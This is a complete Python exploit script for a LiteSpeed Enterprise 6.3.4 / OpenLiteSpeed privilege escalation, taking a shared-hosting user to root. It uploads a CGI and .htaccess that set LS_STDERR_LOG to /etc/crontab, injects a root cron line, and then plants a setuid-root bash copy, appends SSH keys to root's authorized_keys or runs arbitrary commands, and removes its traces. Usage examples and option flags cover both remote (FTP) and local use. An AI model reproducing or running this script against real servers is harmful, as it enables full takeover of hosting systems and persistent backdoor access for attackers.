#!/usr/bin/env python3
"""
lsws_stderr_root.py - LiteSpeed Enterprise 6.3.4 lscgid LS_STDERR_LOG
privilege escalation (shared-hosting user -> root).

Chain
-----
1. A hosting user who can execute CGI and override options with .htaccess
   drops a tiny CGI together with:

       SetEnv LS_STDERR_LOG /etc/crontab

   LS_STDERR_LOG is an internal lscgid variable (the stderr log path, field
   +0xa0 in the request struct). SetEnv from .htaccess lets a user set it.

2. lscgid runs as root. In execute_cgi() it calls fixStderrLogPermission()
   *before* dropping privileges: if the supplied path exists, is a regular
   file (not a symlink), and is owned by someone other than the requesting
   user (uid != 0 for the request), it opens the file as root with
   O_WRONLY|O_CREAT, 0644 and dup2()s it onto the CGI's stderr (fd 2).
   Only afterwards apply_uid_stderr() drops to the user's uid/gid.

3. The CGI writes a cron line to stderr. The open fd was never truncated,
   so the line lands at offset 0 of /etc/crontab. The cron daemon then
   executes the payload script from the user's home directory as root.

Tested against LiteSpeed Enterprise 6.3.4 on CloudLinux / DirectAdmin
(shared hosting, PHP/CGI enabled, AllowOverride enabled). Fixed in 6.3.7.
CVE-2026-163990 (OpenLiteSpeed 1.9.2 is affected via RewriteRule
[E=LS_STDERR_LOG:...] instead of SetEnv; fixed in 1.9.3).

Usage
-----
    # From the attacker's machine with FTP + HTTPS access:
    python3 lsws_stderr_root.py \\
        --host 203.0.113.10 --vhost example.com \\
        --ftp-user hostinguser --ftp-pass 'secret' \\
        --suid --ssh-pubkey ~/.ssh/id_ed25519.pub

    # Already have a shell as the hosting user on the box:
    python3 lsws_stderr_root.py --local --vhost example.com --suid

Options
-------
    --target PATH   root-owned cron file to overwrite (default /etc/crontab).
                    Must exist, be root-owned and not a symlink.
    --dir NAME      subdirectory of the docroot to place the CGI in.
    --cmd 'CMD'     extra shell line to run as root in the payload.
    --suid [PATH]   copy bash to PATH (default /tmp/.lsbash), setuid root.
    --ssh-pubkey F  add the public key(s) in file F to /root/.ssh/authorized_keys.
    --keep          do not remove the uploaded CGI directory afterwards.
"""

import argparse
import ftplib
import getpass
import http.client
import io
import os
import random
import ssl
import string
import sys
import time

CGI_NAME = "x.cgix"
PAYLOAD_NAME = ".lsroot.sh"
LOG_NAME = ".lsroot.log"
DONE_NAME = ".lsroot.done"
MARKER_READY = "READY"

# Reasonable defaults so the clobbered file is left usable after we win.
RESTORE = {
    "/etc/crontab": (
        "SHELL=/bin/bash\n"
        "PATH=/sbin:/bin:/usr/sbin:/usr/bin\n"
        "MAILTO=root\n"
    ),
    "/etc/cron.d/0hourly": (
        "SHELL=/bin/bash\n"
        "PATH=/sbin:/bin:/usr/sbin:/usr/bin\n"
        "MAILTO=root\n"
        "01 * * * * root run-parts /etc/cron.hourly\n"
    ),
    "/etc/cron.daily/logrotate": (
        "#!/bin/sh\n"
        "/usr/sbin/logrotate -s /var/lib/logrotate/logrotate.status /etc/logrotate.conf\n"
        "EXITVALUE=$?\n"
        "if [ $EXITVALUE != 0 ]; then\n"
        '    /usr/bin/logger -t logrotate "ALERT exited abnormally with [$EXITVALUE]"\n'
        "fi\n"
        "exit $EXITVALUE\n"
    ),
}


def build_cgi(user, home, target):
    line = "* * * * * root /bin/bash %s/%s" % (home, PAYLOAD_NAME)
    return (
        "#!/bin/bash\n"
        'printf "Content-Type: text/plain\\r\\n\\r\\n"\n'
        'echo "ok"\n'
        "LINE='%s'\n"
        "{ printf '%%s\\n' \"$LINE\"; head -c 16384 /dev/zero | tr '\\0' '\\n'; } >&2\n"
        "exit 0\n"
    ) % line


def build_htaccess(target):
    return (
        "Options +ExecCGI\n"
        "AddHandler cgi-script .cgix\n"
        "SetEnv LS_STDERR_LOG %s\n"
    ) % target


def build_payload(user, home, target, suid_path, ssh_keys, extra_cmd):
    out = []
    out.append("#!/bin/bash")
    out.append('SELF="%s/%s"' % (home, PAYLOAD_NAME))
    out.append('H="%s"' % home)
    out.append('exec >> "$H/%s" 2>&1' % LOG_NAME)
    out.append('echo "=== $(date -u +%FT%TZ) uid=$(id -u) ==="')
    out.append('if [ "$(id -u)" != "0" ]; then echo "not root"; exit 1; fi')
    out.append('id')
    out.append("")

    if target in RESTORE:
        out.append("cat > %s <<'LSEOF'" % target)
        out.append(RESTORE[target].rstrip("\n"))
        out.append("LSEOF")
        out.append("chmod 644 %s" % target)
        out.append("")

    if ssh_keys:
        out.append("mkdir -p /root/.ssh && chmod 700 /root/.ssh")
        for key in ssh_keys:
            k = key.strip()
            if not k or k.startswith("#"):
                continue
            out.append(
                "grep -qxF '%s' /root/.ssh/authorized_keys 2>/dev/null || echo '%s' >> /root/.ssh/authorized_keys"
                % (k, k)
            )
        out.append("chmod 600 /root/.ssh/authorized_keys")
        out.append("")

    if suid_path:
        out.append("cp -p /bin/bash %s 2>/dev/null || cp -p /bin/sh %s" % (suid_path, suid_path))
        out.append("chown root:root %s && chmod 4755 %s" % (suid_path, suid_path))
        out.append("")

    if extra_cmd:
        out.append(extra_cmd)
        out.append("")

    out.append('{ id; date -u +%%FT%%TZ; } > "$H/%s"' % DONE_NAME)
    out.append('chown %s "$H/%s" "$H/%s" 2>/dev/null' % (user, LOG_NAME, DONE_NAME))
    out.append('chmod 644 "$H/%s" "$H/%s" 2>/dev/null' % (LOG_NAME, DONE_NAME))
    out.append('rm -f -- "$SELF"')
    out.append("")
    return "\n".join(out)


class Transport:
    """Where the web files and the payload live."""

    def __init__(self, local, home, webroot, ftp):
        self.local = local
        self.home = home
        self.webroot = webroot
        self.ftp = ftp  # (host, user, password, tls) or None

    # ---- upload -------------------------------------------------------
    def put_files(self, dirname, files):
        if self.local:
            d = os.path.join(self.webroot, dirname)
            os.makedirs(d, exist_ok=True)
            for name, data in files.items():
                with open(os.path.join(d, name), "wb") as f:
                    f.write(data)
            os.chmod(os.path.join(d, CGI_NAME), 0o755)
            return
        host, user, password, tls = self.ftp
        ftp = ftplib.FTP_TLS() if tls else ftplib.FTP()
        ftp.connect(host, 21, timeout=25)
        ftp.login(user, password)
        if tls:
            ftp.prot_p()
        try:
            ftp.cwd(self.webroot)
            try:
                ftp.mkd(dirname)
            except ftplib.error_perm:
                pass
            ftp.cwd(dirname)
            for name, data in files.items():
                ftp.storbinary("STOR " + name, io.BytesIO(data))
            ftp.cwd("/")
            try:
                ftp.voidcmd("SITE CHMOD 755 %s/%s/%s" % (self.webroot, dirname, CGI_NAME))
            except ftplib.error_perm:
                pass
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

    def put_home(self, name, data):
        if self.local:
            with open(os.path.join(self.home, name), "wb") as f:
                f.write(data)
            return
        host, user, password, tls = self.ftp
        ftp = ftplib.FTP_TLS() if tls else ftplib.FTP()
        ftp.connect(host, 21, timeout=25)
        ftp.login(user, password)
        if tls:
            ftp.prot_p()
        try:
            ftp.storbinary("STOR " + name, io.BytesIO(data))
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

    # ---- result / cleanup ---------------------------------------------
    def exists(self, name):
        if self.local:
            return os.path.exists(os.path.join(self.home, name))
        host, user, password, tls = self.ftp
        ftp = ftplib.FTP_TLS() if tls else ftplib.FTP()
        try:
            ftp.connect(host, 21, timeout=15)
            ftp.login(user, password)
            if tls:
                ftp.prot_p()
            names = ftp.nlst()
            return name in names
        except Exception:
            return False
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

    def read(self, name):
        if self.local:
            try:
                with open(os.path.join(self.home, name), "r", errors="replace") as f:
                    return f.read()
            except OSError:
                return ""
        host, user, password, tls = self.ftp
        buf = io.BytesIO()
        ftp = ftplib.FTP_TLS() if tls else ftplib.FTP()
        try:
            ftp.connect(host, 21, timeout=15)
            ftp.login(user, password)
            if tls:
                ftp.prot_p()
            ftp.retrbinary("RETR " + name, buf.write)
            return buf.getvalue().decode(errors="replace")
        except Exception:
            return ""
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()

    def cleanup_dir(self, dirname, names):
        if self.local:
            d = os.path.join(self.webroot, dirname)
            for n in names:
                try:
                    os.remove(os.path.join(d, n))
                except OSError:
                    pass
            try:
                os.rmdir(d)
            except OSError:
                pass
            return
        host, user, password, tls = self.ftp
        ftp = ftplib.FTP_TLS() if tls else ftplib.FTP()
        try:
            ftp.connect(host, 21, timeout=15)
            ftp.login(user, password)
            if tls:
                ftp.prot_p()
            root = ftp.pwd()
            ftp.cwd(self.webroot)
            ftp.cwd(dirname)
            for n in names:
                try:
                    ftp.delete(n)
                except ftplib.error_perm:
                    pass
            ftp.cwd(root)
            ftp.cwd(self.webroot)
            try:
                ftp.rmd(dirname)
            except ftplib.error_perm:
                pass
        finally:
            try:
                ftp.quit()
            except Exception:
                ftp.close()


def fetch(host, vhost, path, https, timeout=20):
    if https:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(host, 443, timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(host, 80, timeout=timeout)
    try:
        conn.request("GET", path, headers={"Host": vhost, "User-Agent": "Mozilla/5.0"})
        r = conn.getresponse()
        body = r.read(256)
        return r.status, body
    except Exception as e:
        return None, ("%s" % e).encode()
    finally:
        try:
            conn.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser(description="LiteSpeed 6.3.4 LS_STDERR_LOG -> root cron exploit")
    ap.add_argument("--host", required=True, help="web server IP or hostname")
    ap.add_argument("--vhost", required=True, help="virtual host name to send as Host header")
    ap.add_argument("--target", default="/etc/crontab",
                    help="existing root-owned cron file to overwrite (default /etc/crontab)")
    ap.add_argument("--dir", default=None, help="docroot subdirectory to drop the CGI into")
    ap.add_argument("--local", action="store_true",
                    help="run on the server as the hosting user (writes files directly)")
    ap.add_argument("--webroot", default=None,
                    help="docroot path (local mode, default ~/public_html)")
    ap.add_argument("--home", default=None, help="home directory path (default /home/<ftp-user> or $HOME)")
    ap.add_argument("--ftp-host", default=None, help="FTP host (default: --host)")
    ap.add_argument("--ftp-user", default=None)
    ap.add_argument("--ftp-pass", default=None)
    ap.add_argument("--ftp-dir", default="public_html",
                    help="docroot relative to FTP root (default public_html)")
    ap.add_argument("--ftp-tls", action="store_true", help="use explicit FTPS")
    ap.add_argument("--http", action="store_true", help="use plain HTTP instead of HTTPS")
    ap.add_argument("--suid", nargs="?", const="/tmp/.lsbash", default=None,
                    metavar="PATH", help="create a setuid-root copy of bash (default /tmp/.lsbash)")
    ap.add_argument("--ssh-pubkey", default=None, help="file with public key(s) to add to /root/.ssh/authorized_keys")
    ap.add_argument("--cmd", default=None, help="extra shell command to run as root")
    ap.add_argument("--timeout", type=int, default=150, help="seconds to wait for cron (default 150)")
    ap.add_argument("--keep", action="store_true", help="do not remove the uploaded CGI directory")
    a = ap.parse_args()

    if not a.target.startswith("/"):
        print("[-] --target must be an absolute path starting with '/' (got %r)" % a.target, file=sys.stderr)
        return 2

    if not a.suid and not a.ssh_pubkey and not a.cmd:
        print("[-] nothing to do: give at least one of --suid, --ssh-pubkey, --cmd", file=sys.stderr)
        return 2

    if a.local:
        user = getpass.getuser()
        home = a.home or os.path.expanduser("~")
        webroot = a.webroot or os.path.join(home, "public_html")
        ftp = None
    else:
        if not a.ftp_user or not a.ftp_pass:
            print("[-] FTP mode needs --ftp-user and --ftp-pass (or use --local)", file=sys.stderr)
            return 2
        user = a.ftp_user
        home = a.home or "/home/" + user
        webroot = a.ftp_dir
        ftp = (a.ftp_host or a.host, a.ftp_user, a.ftp_pass, a.ftp_tls)

    if a.dir:
        dirname = a.dir.strip("/")
    else:
        dirname = ".lsp" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(6))

    ssh_keys = []
    if a.ssh_pubkey:
        with open(a.ssh_pubkey, "r", errors="replace") as f:
            ssh_keys = [l.strip() for l in f if l.strip()]

    files = {
        ".htaccess": build_htaccess(a.target).encode(),
        CGI_NAME: build_cgi(user, home, a.target).encode(),
    }
    payload = build_payload(user, home, a.target, a.suid, ssh_keys, a.cmd)

    t = Transport(a.local, home, webroot, ftp)
    print("[*] uploading CGI + .htaccess to %s/%s" % (webroot, dirname))
    t.put_files(dirname, files)
    print("[*] uploading root payload to %s/%s" % (home, PAYLOAD_NAME))
    t.put_home(PAYLOAD_NAME, payload.encode())

    url = "/%s/%s" % (dirname, CGI_NAME)
    https = not a.http
    print("[*] triggering %s://%s%s (Host: %s)" % ("https" if https else "http", a.host, url, a.vhost))

    deadline = time.time() + a.timeout
    triggered = False
    last = None
    while time.time() < deadline:
        if not triggered or (time.time() - last) > 15:
            status, body = fetch(a.host, a.vhost, url, https)
            if status is None or status >= 400 or b"ok" not in body:
                if https:
                    s2, b2 = fetch(a.host, a.vhost, url, False)
                    if s2 == 200 and b"ok" in b2:
                        https = False
                        status, body = s2, b2
            triggered = True
            last = time.time()
            print("    GET -> %s %r" % (status, body[:40]))
        time.sleep(3)
        if t.exists(DONE_NAME):
            print("[+] root payload executed")
            break
    else:
        print("[-] no marker after %ds; check cron and the target file %s" % (a.timeout, a.target))
        return 1

    log = t.read(LOG_NAME)
    if log:
        print("[*] %s:" % LOG_NAME)
        for line in log.splitlines()[-15:]:
            print("    " + line)

    if not a.keep:
        try:
            t.cleanup_dir(dirname, list(files.keys()))
            print("[*] removed uploaded CGI directory %s" % dirname)
        except Exception as e:
            print("[!] cleanup failed: %s" % e)

    print("[+] done")
    if a.suid:
        print("    SUID shell: %s  ->  %s -p" % (a.suid, a.suid))
    if a.ssh_pubkey:
        print("    SSH: ssh root@%s" % a.host)
    return 0


if __name__ == "__main__":
    sys.exit(main())
